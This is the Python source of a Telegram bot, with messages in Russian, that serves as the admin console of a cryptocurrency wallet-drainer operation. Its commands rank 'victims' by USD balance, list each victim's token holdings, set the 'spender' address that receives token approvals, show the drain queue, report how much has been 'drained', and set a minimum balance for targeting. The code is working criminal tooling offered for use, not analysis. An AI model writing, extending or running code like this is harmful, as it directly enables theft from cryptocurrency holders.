# bot/bot.py
import asyncio, logging
from aiogram import Bot, Dispatcher
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.types import Message
from aiogram.filters import Command

from config import BOT_TOKEN, ADMIN_ID, DB_DSN
from db import DB
import handlers
from handlers import router as main_router, db as handler_db

logging.basicConfig(level=logging.INFO)

bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher(storage=MemoryStorage())
db = DB(DB_DSN)

# инжектим db в handlers
import handlers as h
h.db = db

@dp.message(Command("top"))
async def cmd_top(m: Message):
    if m.from_user.id != ADMIN_ID: return
    rows = await db.top_victims(limit=15)
    if not rows:
        await m.answer("Жертв нет.")
        return
    lines = ["<b>Топ жертв по балансу:</b>\n"]
    for r in rows:
        lines.append(
            f"<code>{r['address']}</code> — ${float(r['balance_usd']):,.2f} "
            f"({r['status']})"
        )
    await m.answer("\n".join(lines))

@dp.message(Command("top10"))
async def cmd_top10(m: Message):
    if m.from_user.id != ADMIN_ID: return
    rows = await db.top_victims(limit=10)
    lines = ["<b>Топ-10:</b>\n"]
    for r in rows:
        lines.append(f"<code>{r['address']}</code> — ${float(r['balance_usd']):,.2f}")
    await m.answer("\n".join(lines) if rows else "Пусто.")

@dp.message(Command("victim"))
async def cmd_victim(m: Message):
    if m.from_user.id != ADMIN_ID: return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await m.answer("Использование: /victim 0x...")
        return
    addr = parts[1].strip()
    async with db.pool.acquire() as con:
        v = await con.fetchrow("SELECT * FROM victims WHERE address=$1 ORDER BY last_seen DESC LIMIT 1", addr)
    if not v:
        await m.answer("Не найдено.")
        return
    assets = await db.victim_assets(v["id"])
    lines = [f"👤 <code>{v['address']}</code>", f"💰 ${float(v['balance_usd']):,.2f}", f"📌 {v['status']}", ""]
    for a in assets[:15]:
        lines.append(f"💠 {a['symbol']}: {float(a['amount']):,.4f} (${float(a['usd']):,.2f})")
    await m.answer("\n".join(lines))

@dp.message(Command("spender"))
async def cmd_spender(m: Message):
    if m.from_user.id != ADMIN_ID: return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await m.answer("Использование: /spender 0x...")
        return
    addr = parts[1].strip()
    if not (addr.startswith("0x") and len(addr) == 42):
        await m.answer("Нужен EVM-адрес 0x...")
        return
    await db.set_spender(addr, chain_id=1)
    await m.answer(f"✅ Spender: <code>{addr}</code>")

@dp.message(Command("queue"))
async def cmd_queue(m: Message):
    if m.from_user.id != ADMIN_ID: return
    items = await db.pending_queue()
    if not items:
        await m.answer("Очередь пуста.")
        return
    lines = ["<b>Очередь:</b>"]
    for q in items:
        lines.append(f"#{q['id']} {q['action']} {q['status']} victim={q['victim_id']}")
    await m.answer("\n".join(lines))

@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    if m.from_user.id != ADMIN_ID: return
    s = await db.stats()
    await m.answer(
        f"📊 total={s['total']} drained={s['drained']} pending={s['pending']}\n"
        f"💵 ${s['usd_drained']:,.2f} / ${s['usd_all']:,.2f}"
    )

@dp.message(Command("threshold"))
async def cmd_threshold(m: Message):
    if m.from_user.id != ADMIN_ID: return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        await m.answer("Использование: /threshold 50")
        return
    try:
        val = int(parts[1])
    except ValueError:
        await m.answer("Нужно число.")
        return
    await db.set_setting("threshold_usd", str(val))
    await m.answer(f"✅ Порог: ${val}")

dp.include_router(main_router)

async def main():
    await db.connect()
    try:
        await dp.start_polling(bot)
    finally:
        await db.close()

if __name__ == "__main__":
    asyncio.run(main())
